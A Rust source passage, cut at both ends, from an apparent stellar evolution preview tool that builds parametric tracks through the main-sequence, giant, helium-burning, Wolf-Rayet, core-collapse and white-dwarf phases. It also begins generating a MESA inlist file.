    let tams_log_r = zams_log_r + 0.24 + 0.22 * log_m0_tams + 3.0 * eff_f_ov;
    let tams_log_teff = stefan_boltzmann_log_teff(tams_log_l, tams_log_r);

    // RGB / RSG tip targets
    let rgb_tip_log_l = if is_massive {
        (tams_log_l + 0.35).min(log_l_edd - 0.04)
    } else if is_intermediate {
        (tams_log_l + 0.70).min(4.2)
    } else {
        // Low-mass stars climb to the degenerate RGB tip log L ~ 3.35
        (3.32 - 0.10 * feh_dex).clamp(2.9, 3.55)
    };
    let rgb_tip_log_teff = (hayashi_log_teff - 0.05).clamp(3.45, 3.72);

    // Core He burning (HB / Red Clump / Blue Loop) targets
    let he_burn_log_l = if is_massive {
        (rgb_tip_log_l + 0.06).min(log_l_edd - 0.03)
    } else if is_intermediate {
        tams_log_l + 0.48
    } else {
        // Horizontal branch / red clump log L ~ 1.65 - 1.85
        (1.72 - 0.08 * feh_dex).clamp(1.55, 2.05)
    };
    let he_burn_log_teff = if is_massive {
        if is_wr_candidate {
            // Wind stripping drives massive stars blueward toward Wolf-Rayet temperatures
            (4.55 + 0.22 * (m0 / 40.0).clamp(0.5, 1.5)).clamp(4.40, 4.95)
        } else {
            (hayashi_log_teff + 0.05).clamp(3.52, 3.85)
        }
    } else if is_intermediate {
        // Cepheid blue loop
        (hayashi_log_teff + 0.22 + 0.06 * (m0 / 5.0).clamp(0.5, 1.6) - 0.08 * feh_dex)
            .clamp(3.68, 4.05)
    } else {
        // Metal-poor Pop II stars have bluer HB than solar red clump
        (3.68 - 0.20 * feh_dex.min(0.0)).clamp(3.64, 4.08)
    };

    // Late-stage (AGB tip / Supergiant core collapse) targets
    let agb_tip_log_l = if is_massive {
        (he_burn_log_l + 0.08).min(log_l_edd - 0.02)
    } else {
        (3.55 + 0.55 * log_m0.clamp(0.0, 0.9)).clamp(3.45, 4.35)
    };
    let agb_tip_log_teff = if is_massive && is_wr_candidate {
        (he_burn_log_teff + 0.12).clamp(4.55, 5.05)
    } else {
        (hayashi_log_teff - 0.08).clamp(3.44, 3.68)
    };

    // Central T_c and rho_c anchors
    let zams_log_tc = (7.18 + 0.28 * log_m0 - 0.04 * feh_dex).clamp(6.95, 7.68);
    let zams_log_rhoc = (2.05 - 1.08 * log_m0 - 0.08 * feh_dex).clamp(0.15, 2.35);

    let (remnant_mass_target, remnant_label) = expected_remnant_mass_msun(m0, z);
    let min_core_mass = remnant_mass_target.min(m0 * 0.90);

    // Phase boundary fractions along normalized step index u in [0, 1]
    let u_tams = 0.42;
    let u_sgb = 0.50;
    let u_rgb = 0.64;
    let u_he = 0.82;
    let u_agb = if is_massive { 0.95 } else { 0.92 };

    // Hoisted loop invariants
    let inv_n_minus_1 = if n_steps > 1 {
        1.0 / (n_steps - 1) as f64
    } else {
        0.0
    };
    let inv_u_tams = 1.0 / u_tams;
    let inv_du_sgb = 1.0 / (u_sgb - u_tams);
    let inv_du_rgb = 1.0 / (u_rgb - u_sgb);
    let inv_du_he = 1.0 / (u_he - u_rgb);
    let inv_du_agb = 1.0 / (u_agb - u_he);
    let inv_du_end = 1.0 / (1.0 - u_agb);
    let one_minus_z = (1.0 - z).clamp(0.0, 1.0);
    let wind_cache = WindEvalCache::new(wind_scheme, wind_eta, z);
    let inv_m0 = 1.0 / m0;
    let ov_extra_coeff = f_ov * 1.8 * 0.35;
    let ms_he_core_scale = 0.08 * (1.0 + 1.5 * zams_conv_frac);
    let ms_eps_base = 1.2 + 2.8 * log_m0;
    let rgb_eps_base = 4.2 + 1.8 * log_m0;
    let he_eps_base = 5.0 + 1.5 * log_m0;
    let agb_eps_base = 6.0 + 2.0 * log_m0;
    let zams_log_tc_tams = zams_log_tc + 0.16;
    let zams_log_tc_sgb = zams_log_tc + 0.42;
    let zams_log_rhoc_tams = zams_log_rhoc + 0.55;
    let hayashi_plus_004 = hayashi_log_teff + 0.04;
    // Surface convective envelope base in MASS coordinate m/M (not radius!):
    // ~0.75 at 0.5 Msun, ~0.977 at 1.0 Msun (solar M_cz ~ 0.024 Msun), 1.0 (radiative) >= 1.45 Msun.
    let ms_c_env_bot_base = if m0 <= 1.45 {
        let f = ((m0 - 0.5) / 0.95).clamp(0.0, 1.0);
        (1.0 - 0.25 * (1.0 - f).powf(3.2)).clamp(0.70, 1.0)
    } else {
        1.0
    };
    let sgb_rhoc_end = if is_massive { zams_log_rhoc + 1.5 } else { 4.1 };
    // Enforce strictly monotonic He-core mass fraction growth across MS -> SGB -> RGB -> HeBurn -> AGB -> CC
    let sgb_he_core_start = (0.11 + 0.20 * zams_conv_frac)
        .min(0.45)
        .max(ms_he_core_scale);
    let sgb_he_core_end = (0.16 + 0.24 * zams_conv_frac)
        .min(0.50)
        .max(sgb_he_core_start + 0.01);
    let sgb_c_env_start = ms_c_env_bot_base;
    let sgb_eps = (3.0 + 2.2 * log_m0).clamp(2.5, 7.2);
    let rgb_tc_end = if is_massive { 8.22 } else if is_he_wd_progenitor { 7.82 } else { 8.02 };
    let rgb_rhoc_end = if is_massive {
        (3.4 - 0.4 * (log_m0 - LOG10_15)).clamp(2.7, 3.6)
    } else if is_intermediate {
        4.4
    } else {
        5.75
    };
    let raw_rgb_he_core_end = if is_massive {
        (0.28 + 0.22 * zams_conv_frac).min(0.58)
    } else {
        (0.45 * inv_m0).clamp(0.18, 0.52)
    };
    let rgb_he_core_end = raw_rgb_he_core_end
        .max(sgb_he_core_end + 0.025)
        .min(0.68);
    let raw_he_core_he = if is_massive {
        (0.32 + 0.22 * zams_conv_frac).min(0.62)
    } else {
        (0.48 * inv_m0).clamp(0.20, 0.55)
    };
    let he_core_he = raw_he_core_he
        .max(rgb_he_core_end + 0.02)
        .min(0.72);
    let raw_he_core_agb = if is_massive {
        (0.35 + 0.22 * zams_conv_frac).min(0.64)
    } else {
        (remnant_mass_target * inv_m0).clamp(0.22, 0.72)
    };
    let he_core_agb = raw_he_core_agb
        .max(he_core_he + 0.015)
        .min(0.78);
    let he_core_cc = (0.36 + 0.22 * zams_conv_frac)
        .min(0.65)
        .max(he_core_agb + 0.005)
        .min(0.80);
    let co_core_cc = (he_core_cc * 0.90).min(he_core_cc - 0.02);
    let wd_frac = (remnant_mass_target * inv_m0).clamp(0.15, 0.95);
    let tau_sgb_base = tau_ms + tau_sgb;
    let tau_rgb_base = tau_sgb_base + tau_rgb;
    let tau_he_base = tau_rgb_base + tau_he;
    let he_tc_end = if is_massive { 8.55 } else { 8.32 };
    let he_rhoc_start = if is_massive { 3.1 } else { 4.25 };
    let he_rhoc_end = if is_massive { 3.7 } else { 4.75 };
    let agb_tc_end = if is_massive { 9.25 } else { 8.55 };
    let agb_rhoc_end = if is_massive { 7.6 } else { 6.2 };
    let inv_0p45 = 1.0 / 0.45;
    let inv_0p55 = 1.0 / 0.55;
    let has_wind = wind_scheme != MesaWindScheme::None && wind_eta > 0.0;

    // Convex Hertzsprung-Gap / subgiant luminosity endpoint shared by SGB and RGB/RSG tracks
    let sgb_end_log_l = lerp(tams_log_l, rgb_tip_log_l, if is_massive { 0.15 } else { 0.20 });

    let mut track = Vec::with_capacity(n_steps);
    let mut current_mass = m0;
    let mut mass_at_wd_start: Option<f64> = None;
    let mut cached_mass_for_log = current_mass;
    let mut cached_log10_mass = current_mass.max(0.1).log10();
    let mut prev_age_yr = 0.0;

    let mut idx_tams = 0usize;
    let mut idx_rgb_tip = 0usize;
    let mut idx_he_burn = 0usize;
    let mut idx_agb_tip = 0usize;

    let mut peak_log_l = f64::NEG_INFINITY;
    let mut max_log_r = f64::NEG_INFINITY;
    let mut max_conv_core_m = 0.0_f64;
    let mut max_log_tc_k = f64::NEG_INFINITY;
    let mut max_log_rhoc_cgs = f64::NEG_INFINITY;

    for i in 0..n_steps {
        let u = (i as f64) * inv_n_minus_1;

        // Determine phase, physical age, HR coordinates, core (Tc, rhoc), composition, and Kippenhahn zones
        let (
            phase,
            age_yr,
            log_l,
            log_r,
            log_tc,
            log_rhoc,
            center_h1,
            center_he4,
            center_c12,
            he_core_frac,
            co_core_frac,
            conv_core_frac,
            conv_env_bot_frac,
            h_burn_bot_frac,
            h_burn_top_frac,
            he_burn_bot_frac,
            he_burn_top_frac,
            log_eps_nuc_max,
        ) = if u <= u_tams {
            let p = (u * inv_u_tams).clamp(0.0, 1.0);
            let s = smoothstep(p);
            let phase = if i == 0 {
                MesaPhase::Zams
            } else {
                MesaPhase::MainSequence
            };
            let age = tau_ms * p;
            // Share a single ln(p) across all 5 MS power-law exponents
            let (p_135, p_165, p_180, p_115, p_220) = if p > 0.0 {
                let ln_p = p.ln();
                (
                    (1.35 * ln_p).exp(),
                    (1.65 * ln_p).exp(),
                    (1.8 * ln_p).exp(),
                    (1.15 * ln_p).exp(),
                    (2.2 * ln_p).exp(),
                )
            } else {
                (0.0, 0.0, 0.0, 0.0, 0.0)
            };
            let log_l = lerp(zams_log_l, tams_log_l, p_135);
            let log_r = lerp(zams_log_r, tams_log_r, p_165);
            let log_tc = lerp(zams_log_tc, zams_log_tc_tams, p * p.sqrt());
            let log_rhoc = lerp(zams_log_rhoc, zams_log_rhoc_tams, p_180);

            let x_c = (initial_x * (1.0 - p_115)).clamp(0.0, initial_x);
            let y_c = (1.0 - z - x_c).clamp(0.0, 1.0 - z);
            let c_c = 0.0;

            let he_core = ms_he_core_scale * p_220;
            // Convective core recedes slightly during MS for massive stars
            let c_core = if zams_conv_frac > 0.0 {
                (zams_conv_frac * (1.0 - 0.30 * p)).max(0.0)
            } else {
                0.0
            };
            // Surface convective envelope in mass coordinate (~0.75 at 0.5 Msun, ~0.977 at 1 Msun, 1.0 > 1.45 Msun)
            let c_env_bot = if m0 <= 1.45 {
                (ms_c_env_bot_base + 0.005 * s).min(1.0)
            } else {
                1.0
            };
            let h_top = if c_core > 0.0 {
                (c_core + 0.05).min(0.85)
            } else {
                (0.18 * (1.0 - 0.25 * p)).max(0.08)
            };
            let eps = (ms_eps_base + 0.4 * p).clamp(0.5, 6.5);
            (
                phase,
                age,
                log_l,
                log_r,
                log_tc,
                log_rhoc,
                x_c,
                y_c,
                c_c,
                he_core,
                0.0,
                c_core,
                c_env_bot.clamp(0.25, 1.0),
                0.0,
                h_top,
                0.0,
                0.0,
                eps,
            )
        } else if u <= u_sgb {
            if idx_tams == 0 {
                idx_tams = i.saturating_sub(1);
            }
            let p = ((u - u_tams) * inv_du_sgb).clamp(0.0, 1.0);
            let s = smoothstep(p);
            let age = tau_ms + tau_sgb * p;
            let sgb_log_l = lerp(tams_log_l, sgb_end_log_l, s);
            let sgb_log_teff = lerp(tams_log_teff, hayashi_plus_004, s);
            let log_r = 0.5 * (sgb_log_l - 4.0 * (sgb_log_teff - LOG_T_EFF_SUN));
            let log_tc = lerp(zams_log_tc_tams, zams_log_tc_sgb, s);
            let log_rhoc = lerp(zams_log_rhoc_tams, sgb_rhoc_end, s);
            let he_core = lerp(sgb_he_core_start, sgb_he_core_end, s);
            let c_env_bot = lerp(sgb_c_env_start, 0.45, s);
            (
                MesaPhase::Subgiant,
                age,
                sgb_log_l,
                log_r,
                log_tc,
                log_rhoc,
                0.0,
                one_minus_z,
                0.0,
                he_core,
                0.0,
                0.0,
                c_env_bot.clamp(0.25, 1.0),
                he_core,
                (he_core + 0.06).min(0.95),
                0.0,
                0.0,
                sgb_eps,
            )
        } else if u <= u_rgb {
            let p = ((u - u_sgb) * inv_du_rgb).clamp(0.0, 1.0);
            let s = smoothstep(p);
            let age = tau_sgb_base + tau_rgb * p;
            let log_l = lerp(sgb_end_log_l, rgb_tip_log_l, p.powf(0.85));
            let log_teff = lerp(hayashi_plus_004, rgb_tip_log_teff, s);
            let log_r = 0.5 * (log_l - 4.0 * (log_teff - LOG_T_EFF_SUN));
            let log_tc = lerp(zams_log_tc_sgb, rgb_tc_end, s);
            let log_rhoc = lerp(sgb_rhoc_end, rgb_rhoc_end, s);
            let he_core = lerp(sgb_he_core_end, rgb_he_core_end, s);
            // First dredge-up: deep convective envelope reaches close to H-burning shell
            let c_env_bot = lerp(0.45, (he_core + 0.07).min(0.85), s);
            let phase = if is_massive {
                MesaPhase::Supergiant
            } else {
                MesaPhase::Rgb
            };
            let eps = (rgb_eps_base + 1.2 * s).clamp(4.0, 8.2);
            (
                phase,
                age,
                log_l,
                log_r,
                log_tc,
                log_rhoc,
                0.0,
                one_minus_z,
                0.0,
                he_core,
                0.0,
                0.0,
                c_env_bot.clamp(he_core + 0.04, 0.98),
                he_core,
                (he_core + 0.045).min(0.95),
                0.0,
                0.0,
                eps,
            )
        } else if u <= u_he {
            if idx_rgb_tip == 0 {
                idx_rgb_tip = i.saturating_sub(1);
            }
            let p = ((u - u_rgb) * inv_du_he).clamp(0.0, 1.0);
            let s = smoothstep(p);
            let age = tau_rgb_base + tau_he * p;
            if is_he_wd_progenitor {
                // M < 0.65 Msun fails to ignite core He burning; continues RGB shell burning to He core limit
                let log_l = lerp(rgb_tip_log_l, rgb_tip_log_l + 0.12, s);
                let log_teff = lerp(rgb_tip_log_teff, (rgb_tip_log_teff - 0.02).clamp(3.44, 3.72), s);
                let log_r = 0.5 * (log_l - 4.0 * (log_teff - LOG_T_EFF_SUN));
                let log_tc = lerp(rgb_tc_end, 7.86, s);
                let log_rhoc = lerp(rgb_rhoc_end, 5.95, s);
                let he_core = lerp(rgb_he_core_end, wd_frac.max(rgb_he_core_end), s);
                let c_env_bot = (he_core + 0.06).clamp(he_core + 0.04, 0.98);
                (
                    MesaPhase::Rgb,
                    age,
                    log_l,
                    log_r,
                    log_tc,
                    log_rhoc,
                    0.0,
                    one_minus_z,
                    0.0,
                    he_core,
                    0.0,
                    0.0,
                    c_env_bot,
                    he_core,
                    (he_core + 0.04).min(0.96),
                    0.0,
                    0.0,
                    (rgb_eps_base + 1.0).clamp(4.0, 7.8),
                )
            } else {
                // Smooth excursion to HB / Blue Loop / WR
                let loop_env = if is_intermediate {
                    let sv = (std::f64::consts::PI * p).sin().max(0.0);
                    let s2 = sv.sqrt();
                    s2 * s2.sqrt()
                } else {
                    0.0
                };
                let log_l = if is_massive {
                    lerp(rgb_tip_log_l, he_burn_log_l, s)
                } else if is_intermediate {
                    lerp(rgb_tip_log_l, he_burn_log_l, (p * 3.0).min(1.0)) + 0.08 * loop_env
                } else {
                    lerp(rgb_tip_log_l, he_burn_log_l, (p * 4.5).min(1.0))
                };
                let log_teff = if is_massive && is_wr_candidate {
                    lerp(rgb_tip_log_teff, he_burn_log_teff, s)
                } else if is_intermediate {
                    lerp(rgb_tip_log_teff, he_burn_log_teff, loop_env)
                } else {
                    lerp(rgb_tip_log_teff, he_burn_log_teff, (p * 4.0).min(1.0))
                };
                let log_r = 0.5 * (log_l - 4.0 * (log_teff - LOG_T_EFF_SUN));
                let log_tc = lerp(8.08, he_tc_end, s);
                let log_rhoc = lerp(he_rhoc_start, he_rhoc_end, s);

                // Share a single p^0.1 across p^1.1 and p^1.2
                let (p_1p1, p_1p2) = if p > 0.0 {
                    let p01 = (0.1 * p.ln()).exp();
                    let p11 = p * p01;
                    (p11, p11 * p01)
                } else {
                    (0.0, 0.0)
                };
                let y_c = ((1.0 - z) * (1.0 - p_1p1)).clamp(0.0, 1.0 - z);
                let c_c = ((1.0 - z - y_c) * 0.55).clamp(0.0, 1.0 - z);
                let he_core = lerp(rgb_he_core_end, he_core_he, s);
                // Convective He-burning core encloses the growing CO core: co_core <= c_core <= he_burn_top <= he_core
                let c_core = (he_core * 0.56 * (1.0 - 0.12 * p)).max(0.04).min(he_core);
                let co_core = (he_core * 0.45 * p_1p2).min(c_core);
                let he_burn_top = c_core.max(co_core).min(he_core);
                let c_env_bot = if is_massive && is_wr_candidate {
                    0.98
                } else if is_intermediate {
                    lerp(0.42, 0.82, loop_env)
                } else {
                    0.68
                };
                let phase = if is_massive && is_wr_candidate && p > 0.45 {
                    MesaPhase::WolfRayet
                } else {
                    MesaPhase::CoreHeBurn
                };
                let eps = (he_eps_base + 0.8 * p).clamp(4.5, 8.8);
                (
                    phase,
                    age,
                    log_l,
                    log_r,
                    log_tc,
                    log_rhoc,
                    0.0,
                    y_c,
                    c_c,
                    he_core,
                    co_core,
                    c_core,
                    c_env_bot.clamp(he_core + 0.04, 1.0),
                    he_core,
                    (he_core + 0.035).min(0.96),
                    0.0,
                    he_burn_top,
                    eps,
                )
            }
        } else if u <= u_agb {
            if idx_he_burn == 0 {
                idx_he_burn = i.saturating_sub(1);
            }
            let p = ((u - u_he) * inv_du_agb).clamp(0.0, 1.0);
            let s = smoothstep(p);
            let age = tau_he_base + tau_late * 0.85 * p;
            if is_he_wd_progenitor {
                // Remains on upper RGB until envelope loss exposes the He WD core (no AGB / no CO core)
                let log_l = lerp(rgb_tip_log_l + 0.12, rgb_tip_log_l + 0.18, s);
                let log_teff = (rgb_tip_log_teff - 0.02).clamp(3.44, 3.72);
                let log_r = 0.5 * (log_l - 4.0 * (log_teff - LOG_T_EFF_SUN));
                let log_tc = lerp(7.86, 7.88, s);
                let log_rhoc = lerp(5.95, 6.08, s);
                let he_core = wd_frac.max(rgb_he_core_end);
                (
                    MesaPhase::Rgb,
                    age,
                    log_l,
                    log_r,
                    log_tc,
                    log_rhoc,
                    0.0,
                    one_minus_z,
                    0.0,
                    he_core,
                    0.0,
                    0.0,
                    (he_core + 0.05).min(0.98),
                    he_core,
                    (he_core + 0.025).min(0.98),
                    0.0,
                    0.0,
                    (rgb_eps_base + 1.1).clamp(4.0, 7.9),
                )
            } else {
                let log_l = lerp(he_burn_log_l, agb_tip_log_l, s);
                let log_teff = lerp(he_burn_log_teff, agb_tip_log_teff, s);
                let log_r = 0.5 * (log_l - 4.0 * (log_teff - LOG_T_EFF_SUN));
                let log_tc = lerp(he_tc_end, agb_tc_end, s);
                let log_rhoc = lerp(he_rhoc_end, agb_rhoc_end, s);

                let he_core = lerp(he_core_he, he_core_agb, s);
                let co_core_start = he_core_he * 0.45;
                let co_core_end = (he_core_agb * 0.88).min(he_core_agb - 0.02).max(co_core_start);
                let co_core = lerp(co_core_start, co_core_end, s).min(he_core - 0.02).max(0.0);
                let c_core = if is_massive { co_core * 0.45 } else { 0.0 };
                let c_env_bot = if is_massive && is_wr_candidate {
                    0.99
                } else {
                    (he_core + 0.05).min(0.95)
                };
                let phase = if is_massive {
                    if is_wr_candidate {
                        MesaPhase::WolfRayet
                    } else {
                        MesaPhase::Supergiant
                    }
                } else {
                    MesaPhase::Agb
                };
                let eps = (agb_eps_base + 1.5 * s).clamp(5.5, 10.5);
                (
                    phase,
                    age,
                    log_l,
                    log_r,
                    log_tc,
                    log_rhoc,
                    0.0,
                    0.0,
                    if is_massive { 0.15 * (1.0 - s) } else { 0.42 },
                    he_core,
                    co_core,
                    c_core,
                    c_env_bot,
                    he_core,
                    (he_core + 0.025).min(0.98),
                    co_core,
                    (co_core + 0.025).min(he_core),
                    eps,
                )
            }
        } else {
            if idx_agb_tip == 0 {
                idx_agb_tip = i.saturating_sub(1);
            }
            let p = ((u - u_agb) * inv_du_end).clamp(0.0, 1.0);
            let s = smoothstep(p);
            let age = tau_he_base + tau_late * (0.85 + 0.15 * p);
            if is_massive {
                // Pre-SN core contraction to Fe core collapse
                let log_l = agb_tip_log_l + 0.02 * s;
                let log_teff = agb_tip_log_teff;
                let log_r = 0.5 * (log_l - 4.0 * (log_teff - LOG_T_EFF_SUN));
                let log_tc = lerp(9.25, 9.85, s);
                let log_rhoc = lerp(7.6, 9.6, s);
                (
                    MesaPhase::CoreCollapse,
                    age,
                    log_l,
                    log_r,
                    log_tc,
                    log_rhoc,
                    0.0,
                    0.0,
                    0.0,
                    he_core_cc,
                    co_core_cc,
                    co_core_cc * 0.35,
                    0.99,
                    he_core_cc,
                    (he_core_cc + 0.02).min(0.99),
                    co_core_cc,
                    (co_core_cc + 0.02).min(he_core_cc),
                    11.2,
                )
            } else {
                // Post-AGB / post-RGB blueward excursion -> White Dwarf cooling track
                let start_log_l = if is_he_wd_progenitor {
                    rgb_tip_log_l + 0.18
                } else {
                    agb_tip_log_l
                };
                let start_log_teff = if is_he_wd_progenitor {
                    (rgb_tip_log_teff - 0.02).clamp(3.44, 3.72)
                } else {
                    agb_tip_log_teff
                };
                let log_l = lerp(start_log_l, -1.2, p.powf(1.6));
                let log_teff = if p < 0.45 {
                    lerp(start_log_teff, 5.05, p * inv_0p45)
                } else {
                    lerp(5.05, 4.35, (p - 0.45) * inv_0p55)
                };
                let log_r = 0.5 * (log_l - 4.0 * (log_teff - LOG_T_EFF_SUN));
                let log_tc = if is_he_wd_progenitor {
                    lerp(7.88, 7.35, s)
                } else {
                    lerp(8.55, 7.65, s)
                };
                let log_rhoc = if is_he_wd_progenitor {
                    lerp(6.08, 6.20, s)
                } else {
                    lerp(6.2, 6.45, s)
                };
                (
                    MesaPhase::WhiteDwarf,
                    age,
                    log_l,
                    log_r,
                    log_tc,
                    log_rhoc,
                    0.0,
                    if is_he_wd_progenitor { one_minus_z } else { 0.0 },
                    if is_he_wd_progenitor { 0.0 } else { 0.45 },
                    wd_frac,
                    if is_he_wd_progenitor { 0.0 } else { wd_frac * 0.96 },
                    0.0,
                    1.0,
                    0.0,
                    0.0,
                    0.0,
                    0.0,
                    -10.0,
                )
            }
        };

        let mut log_l = log_l;
        let mut log_r = log_r;
        let mut log_teff = stefan_boltzmann_log_teff(log_l, log_r);
        let dt_yr = (age_yr - prev_age_yr).max(0.0);
        prev_age_yr = age_yr;

        let mdot = if has_wind {
            wind_cache.eval(&WindEvalState {
                mass_msun: current_mass,
                log_l_lsun: log_l,
                log_r_rsun: log_r,
                log_teff_k: log_teff,
                metallicity_z: z,
                phase,
            })
        } else {
            0.0
        };

        if i > 0 {
            if !is_massive && phase == MesaPhase::WhiteDwarf {
                // Planetary nebula / envelope ejection reaches remnant mass (< 1.4 Msun)
                // cleanly by end of WD phase regardless of wind_scheme or n_steps.
                let start_m = *mass_at_wd_start.get_or_insert(current_mass);
                let p_wd = ((u - u_agb) * inv_du_end).clamp(0.0, 1.0);
                let target_m = lerp(start_m, min_core_mass, smoothstep(p_wd));
                let dm = if has_wind { (mdot * dt_yr).max(0.0) } else { 0.0 };
                current_mass = (current_mass - dm).min(target_m).max(min_core_mass);
            } else if has_wind {
                let dm = (mdot * dt_yr).max(0.0);
                current_mass = (current_mass - dm).max(min_core_mass);
            }
        }

        if current_mass != cached_mass_for_log {
            cached_mass_for_log = current_mass;
            cached_log10_mass = current_mass.max(0.1).log10();
        }
        // Enforce Eddington luminosity cap using current_mass (preserving exact Stefan-Boltzmann)
        let current_log_l_edd = cached_log10_mass + LOG10_3P2E4;
        if log_l > current_log_l_edd - 0.02 {
            log_l = current_log_l_edd - 0.02;
            log_r = 0.5 * (log_l - 4.0 * (log_teff - LOG_T_EFF_SUN));
            log_teff = stefan_boltzmann_log_teff(log_l, log_r);
        }

        let log_g = LOG_G_SUN_CGS + cached_log10_mass - 2.0 * log_r;
        let log_mdot = if mdot > 1e-20 { mdot.log10() } else { -20.0 };

        // Convert fractional mass coordinates into physical [M_sun], bounded strictly by current_mass.
        // Preserve finite He-burning shells for stripped WR stars instead of collapsing to zero thickness.
        let he_core_m = (he_core_frac * m0).clamp(0.0, current_mass);
        let co_core_cap = if is_massive && he_core_m > 0.25 && he_burn_top_frac > he_burn_bot_frac {
            (he_core_m * 0.90).min(he_core_m - 0.05).max(0.0)
        } else {
            he_core_m
        };
        let co_core_m = (co_core_frac * m0).clamp(0.0, co_core_cap);
        let conv_core_m = (conv_core_frac * m0).clamp(0.0, current_mass);
        let overshoot_m = if conv_core_m > 0.0 {
            (conv_core_m + ov_extra_coeff * m0.min(current_mass)).clamp(conv_core_m, current_mass)
        } else {
            0.0
        };
        let conv_env_bot_m = (conv_env_bot_frac * current_mass).clamp(conv_core_m, current_mass);
        // Disable H-burning shell if wind stripping has completely removed the H envelope
        let (h_bot_m, h_top_m) = if h_burn_top_frac <= h_burn_bot_frac
            || (h_burn_bot_frac > 0.0 && current_mass <= he_core_m + 1.0e-3)
        {
            (0.0, 0.0)
        } else {
            let hb = (h_burn_bot_frac * m0).clamp(0.0, current_mass);
            let ht = (h_burn_top_frac * m0).clamp(hb, current_mass);
            (hb, ht)
        };
        let (he_bot_m, he_top_m) = if he_burn_top_frac <= he_burn_bot_frac {
            (0.0, 0.0)
        } else if he_burn_bot_frac > 0.0 {
            // Shell He burning sits between co_core_m and he_core_m
            let heb = co_core_m.min(he_core_m);
            let het = (he_burn_top_frac * m0).clamp(heb, he_core_m);
            let het = if het <= heb && he_core_m > heb + 1.0e-3 {
                (heb + (he_core_m - heb) * 0.35).min(he_core_m)
            } else {
                het
            };
            (heb, het)
        } else {
            let het = (he_burn_top_frac * m0).clamp(co_core_m, he_core_m);
            (0.0, het)
        };

        if log_l > peak_log_l {
            peak_log_l = log_l;
        }
        if log_r > max_log_r {
            max_log_r = log_r;
        }
        if conv_core_m > max_conv_core_m {
            max_conv_core_m = conv_core_m;
        }
        if log_tc > max_log_tc_k {
            max_log_tc_k = log_tc;
        }
        if log_rhoc > max_log_rhoc_cgs {
            max_log_rhoc_cgs = log_rhoc;
        }

        track.push(MesaTrackPoint {
            model_number: i + 1,
            age_yr,
            log_age_yr: age_yr.max(1.0).log10(),
            phase,
            mass_msun: current_mass,
            he_core_mass_msun: he_core_m,
            co_core_mass_msun: co_core_m,
            log_l_lsun: log_l,
            log_teff_k: log_teff,
            log_r_rsun: log_r,
            log_g_cgs: log_g,
            log_tc_k: log_tc,
            log_rhoc_cgs: log_rhoc,
            center_h1,
            center_he4,
            center_c12,
            log_mdot_msun_yr: log_mdot,
            conv_core_top_msun: conv_core_m,
            overshoot_top_msun: overshoot_m,
            conv_env_bot_msun: conv_env_bot_m,
            h_burn_bot_msun: h_bot_m,
            h_burn_top_msun: h_top_m,
            he_burn_bot_msun: he_bot_m,
            he_burn_top_msun: he_top_m,
            log_eps_nuc_max,
        });
    }

    let last_idx = track.len().saturating_sub(1);
    let make_marker = |id: &str, label: &str, idx: usize| -> MesaPhaseMarker {
        let pt = &track[idx.min(last_idx)];
        MesaPhaseMarker {
            id: id.to_string(),
            label: label.to_string(),
            step_index: idx.min(last_idx),
            age_yr: pt.age_yr,
            mass_msun: pt.mass_msun,
            log_l_lsun: pt.log_l_lsun,
            log_teff_k: pt.log_teff_k,
            log_tc_k: pt.log_tc_k,
            log_rhoc_cgs: pt.log_rhoc_cgs,
        }
    };

    let mut markers = vec![
        make_marker("zams", "ZAMS", 0),
        make_marker("tams", "TAMS", idx_tams),
        make_marker(
            "rgb_tip",
            if is_massive { "RSG Ignition" } else { "RGB Tip" },
            idx_rgb_tip,
        ),
    ];
    if !is_he_wd_progenitor {
        markers.push(make_marker("he_exhaust", "He Exhaustion", idx_he_burn));
    }
    markers.push(make_marker(
        "end",
        if is_massive {
            "Core Collapse"
        } else if is_he_wd_progenitor {
            "He WD Cooling"
        } else {
            "WD Cooling"
        },
        last_idx,
    ));

    let max_conv_core_frac = max_conv_core_m * inv_m0;

    let final_pt = &track[last_idx];
    let total_lifetime_myr = final_pt.age_yr * INV_1E6;
    let ms_lifetime_myr = tau_ms * INV_1E6;
    let zams_teff_k = (LN_10 * zams_log_teff).exp();

    let resolved = MesaResolvedConfig {
        preset: req
            .preset
            .as_deref()
            .map(|p| sanitize_mesa_identifier(p, "custom")),
        initial_mass_msun: m0,
        metallicity_z: z,
        feh_dex,
        initial_y,
        initial_x,
        overshoot_f_ov: f_ov,
        wind_scheme,
        wind_eta,
        mixing_length_alpha: alpha_mlt,
        n_steps,
        project_name: project_name.clone(),
    };

    let summary = MesaSummary {
        zams_log_l,
        zams_log_teff,
        zams_radius_rsun: 10.0_f64.powf(zams_log_r),
        ms_lifetime_myr,
        total_lifetime_myr,
        peak_log_l,
        max_radius_rsun: 10.0_f64.powf(max_log_r),
        final_mass_msun: final_pt.mass_msun,
        total_mass_lost_msun: (m0 - final_pt.mass_msun).max(0.0),
        max_conv_core_frac,
        max_log_tc_k,
        max_log_rhoc_cgs,
        remnant_type: remnant_label.to_string(),
        spectral_type_zams: spectral_type_from_teff(zams_teff_k).to_string(),
        feh_dex,
    };

    let inlist_project = generate_mesa_inlist(&resolved);
    let run_mesa_sh = generate_mesa_run_script(&resolved);

    MesaToolkitResult {
        toolkit_id: "mesa".to_string(),
        engine_mode: "analytical_preview".to_string(),
        engine_label: "Analytical Preview (MIST/Tout+96 Parametric)".to_string(),
        config: resolved,
        summary,
        track,
        markers,
        inlist_project,
        run_mesa_sh,
        bibtex: MESA_BIBTEX.to_string(),
        upstream_executed: false,
        upstream_note: None,
    }
}

// ---------------------------------------------------------------------------
// Reproducible Exporters (`inlist_project` & `run_mesa.sh`)
// ---------------------------------------------------------------------------

/// Generate a canonical MESA r24.08.1 `inlist_project` Fortran namelist.
pub fn generate_mesa_inlist(cfg: &MesaResolvedConfig) -> String {
    let safe_name = sanitize_mesa_identifier(&cfg.project_name, "halosight_mesa_run");
    let f0 = (cfg.overshoot_f_ov * 0.25).clamp(0.001, 0.01);
    let cool_rgb = cfg.wind_scheme.mesa_cool_rgb_name();
    let cool_agb = cfg.wind_scheme.mesa_cool_agb_name();
    let hot_wind = cfg.wind_scheme.mesa_hot_name();
    let reimers_eta = if cfg.wind_scheme == MesaWindScheme::Reimers
        || cfg.wind_scheme == MesaWindScheme::Blocker
    {
        cfg.wind_eta
    } else {
        0.0
    };
    let blocker_eta = if cfg.wind_scheme == MesaWindScheme::Blocker {
        cfg.wind_eta
    } else {
        0.0
    };
    let dutch_eta = if cfg.wind_scheme == MesaWindScheme::Dutch {
        cfg.wind_eta
    } else {
        0.0
    };

    format!(
        r#"! MESA 1D Stellar Evolution inlist_project
! Generated by HaloSight MESA Studio (Paxton et al. 2011, 2019)
! Project: {safe_name}

